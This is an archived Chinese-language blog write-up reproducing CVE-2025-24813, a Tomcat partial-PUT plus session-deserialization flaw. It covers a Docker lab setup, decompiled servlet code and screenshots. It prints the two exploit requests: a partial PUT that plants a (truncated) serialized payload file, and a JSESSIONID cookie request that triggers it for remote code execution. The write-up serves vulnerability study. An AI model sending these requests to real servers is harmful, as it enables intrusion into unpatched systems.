---
title: Tomcat-session反序列化分析
author: Y0n3er
blog_name: Y0n3er's Blog
blog_url: https://y0n3er.github.io/
source_url: https://y0n3er.github.io/2025/03/Tomcat-session%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E5%88%86%E6%9E%90
published_at: '2025-03-24'
archived_at: '2027-01-01'
category: 01-web-security
tags: []
summary: 'CVE-2025-24813，跟的不是很细，大概复现了一下 环境搭建可以本地搭，我这里为了方便直接用docker了 123456789101112131415version: ''3.8''services: tomcat:
  image: tomcat:9.0.8-jre8-slim container_name: CVE...'
license: 版权归原作者所有
content_hash: sha256:0d8f12c103f839aa085955931e5be9e4b9b43731cf4f106b1c65d70959ee319a
---

> **原文标题**：Tomcat-session反序列化分析
> **作者 / 博客**：Y0n3er（[Y0n3er's Blog](https://y0n3er.github.io/)）
> **原文链接**：<https://y0n3er.github.io/2025/03/Tomcat-session%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E5%88%86%E6%9E%90>
> **发布日期**：2025-03-24 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

CVE-2025-24813，跟的不是很细，大概复现了一下

## 环境搭建

可以本地搭，我这里为了方便直接用docker了

```java
version: '3.8'
services:
  tomcat:
    image: tomcat:9.0.8-jre8-slim
    container_name: CVE-2025-24813
    volumes:
      - ./web.xml:/usr/local/tomcat/conf/web.xml
      - ./context.xml:/usr/local/tomcat/conf/context.xml
      - ./commons-collections-3.2.1.jar:/usr/local/tomcat/webapps/ROOT/WEB-INF/lib/commons-collections-3.2.1.jar
    ports:
      - "8080:8080"
      - "8000:8000"
    environment:
      - CATALINA_OPTS=-Xdebug -Xrunjdwp:transport=dt_socket,server=y,suspend=n,address=0.0.0.0:8000
```

然后把里面的lib拷出来加到idea库里面即可（不要用win上下载的tomcat的lib，代码会对不上）

## 利用条件

- DefaultServlet 写入功能启用：需在 `web.xml` 中配置 `readonly=false`
- Partial PUT 请求支持：Tomcat 默认支持分块上传
- 文件会话持久化启用：需在 `context.xml` 中配置 `PersistentManager` 和 `FileStore`
- 存在反序列化利用链：类路径下需包含存在漏洞的库

## 影响范围

- 9.0.0.M1 <= tomcat <= 9.0.98
- 10.1.0-M1 <= tomcat <= 10.1.34
- 11.0.0-M1 <= tomcat <= 11.0.2

## 漏洞分析

### 文件写入

同样是PUT请求造成的，这个爆出老多次漏洞了，但是之前没分析过。。。

```java
protected void doPut(HttpServletRequest req, HttpServletResponse resp) throws ServletException, IOException {
    if (this.readOnly) {
        this.sendNotAllowed(req, resp);
    } else {
        String path = this.getRelativePath(req);
        WebResource resource = this.resources.getResource(path);
        Range range = this.parseContentRange(req, resp);
        if (range != null) {
            InputStream resourceInputStream = null;

            try {
                if (range == IGNORE) {
                    resourceInputStream = req.getInputStream();
                } else {
                    File contentFile = this.executePartialPut(req, range, path);
                    resourceInputStream = new FileInputStream(contentFile);
                }

                if (this.resources.write(path, (InputStream)resourceInputStream, true)) {
                    if (resource.exists()) {
                        resp.setStatus(204);
                    } else {
                        resp.setStatus(201);
                    }
                } else {
                    resp.sendError(409);
                }
            } finally {
                if (resourceInputStream != null) {
                    try {
                        ((InputStream)resourceInputStream).close();
                    } catch (IOException var13) {
                    }
                }

            }

        }
    }
}
```

首先就有个if 判断，readOnly默认为true，所以需要改配置文件为false才能走下去

然后是`parseContentRange` 函数，这个即处理请求头中**`Content-Range: bytes 0-1000/1200`**的逻辑

![image.png](./images/01.webp)

先继续往下，来到下面这一行，跟进

```java
File contentFile = this.executePartialPut(req, range, path);
```

这个函数即造成漏洞的一个地方

```java
File tempDir = (File)this.getServletContext().getAttribute("javax.servlet.context.tempdir");
String convertedResourcePath = path.replace('/', '.');
File contentFile = new File(tempDir, convertedResourcePath);
```

会获取一个临时目录，然后将路径的`/`替换为`.`

![image.png](./images/02.webp)

临时目录路径为`/usr/local/tomcat/work/Catalina/localhost/ROOT` ，然后在这个目录创建了一个`.poc.session` 的文件，后续在下面设置文件的大小

![image.png](./images/03.webp)

这也是请求头那么设置的原因，相当于分段传输，后续将post传入的内容写入到创建的文件中

![image.png](./images/04.webp)

后续传入文件会显示409

```
PUT /poc/session HTTP/1.1
Host: 192.168.188.129:8080
Content-Length: 1000
Content-Range: bytes 0-1000/1200

{{base64dec(rO0ABXNyABF......)}}
```

![image.png](./images/05.webp)

但是实际上已经传入成功，因为写入的逻辑已经走完了

![image.png](./images/06.webp)

后续就是利用，其实就是结合CVE-2020-9484的漏洞

### 反序列化

**漏洞点在FileStore#load**

![image.png](./images/07.webp)

可以看到这个地方默认加载的目录就是我们上面写入文件的地方，然后会进入到之前的老洞反序列化逻辑中

![image.png](./images/08.webp)

![image.png](./images/09.webp)

最终造成rce

```
GET / HTTP/1.1
Host: 192.168.188.129:8080
Cookie: JSESSIONID=.poc
```

![image.png](./images/10.webp)

感觉这个洞更像是CVE-2020-9484的绕过，测试的时候发现这两个包发送间隔不能太长那个缓存文件似乎会自动删除

## 参考

<https://www.bilibili.com/video/BV14dQjYcEc5/?vd_source=fdbccecc8d1a39a2449860e47c52b6e7>

<https://github.com/charis3306/CVE-2025-24813>

[https://boogipop.com/2025/03/13/CVE-2025-24813 Tomcat Session 反序列化组合拳/](https://boogipop.com/2025/03/13/CVE-2025-24813%20Tomcat%20Session%20%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E7%BB%84%E5%90%88%E6%8B%B3/)
